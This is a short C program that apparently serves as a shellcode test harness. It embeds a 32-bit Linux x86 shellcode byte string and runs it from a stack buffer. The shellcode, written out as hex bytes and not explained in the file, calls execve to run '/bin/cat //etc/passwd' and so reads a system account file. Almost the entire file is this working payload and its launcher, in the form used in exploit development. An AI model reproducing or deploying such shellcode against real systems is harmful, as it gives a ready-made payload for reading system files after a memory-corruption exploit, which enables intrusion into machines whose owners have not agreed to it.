#include <stdio.h>
#include <string.h>

char shellcode[] =
    "\x31\xd2"
    "\x52"
    "\x68\x73\x73\x77\x64"
    "\x68\x63\x2f\x70\x61"
    "\x68\x2f\x2f\x65\x74"
    "\x89\xe6"
    "\x52"
    "\x68\x2f\x63\x61\x74"
    "\x68\x2f\x62\x69\x6e"
    "\x89\xe3"
    "\x52"
    "\x56"
    "\x53"
    "\x89\xe1"
    "\x8d\x42\x0b"
    "\xcd\x80";

int main()
{
    char buf[100];
    memcpy(buf, shellcode, sizeof(shellcode));
    printf("Shellcode length: %u bytes\n", (unsigned int)strlen(shellcode));
    printf("Executing shellcode from stack...\n\n");
    ((void (*)())buf)();
    return 0;
}
